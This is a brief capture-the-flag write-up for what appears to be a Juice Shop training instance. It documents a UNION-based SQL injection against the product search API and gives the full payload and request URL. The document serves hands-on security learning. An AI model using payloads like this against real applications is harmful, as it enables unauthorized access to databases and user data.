### Technique used
- SQL Injection
- Union SQL injection

### Tool used
- Web Browser
- Keyboard

### Attack Type
- Injection

### How to reproduce
- In the browser search bar, estimate number of columns by testing and adding a column until no error is shown
- Injection directly to the API (`/rest/products`): `')) UNION SELECT '1', '2', '3', '4', '5', '6', '7', '8', '9' FROM sqlite_master--`
- Need to have the same amount of columns
- `')`closes the original query
- `UNION SELECT` combines results from Users table
- Url: `https://ctf.juice.cyber.epitest.eu/rest/products/search?q=')) UNION SELECT '1', '2', '3', '4', '5', '6', '7', '8', '9' FROM sqlite_master--`

### Flag
- 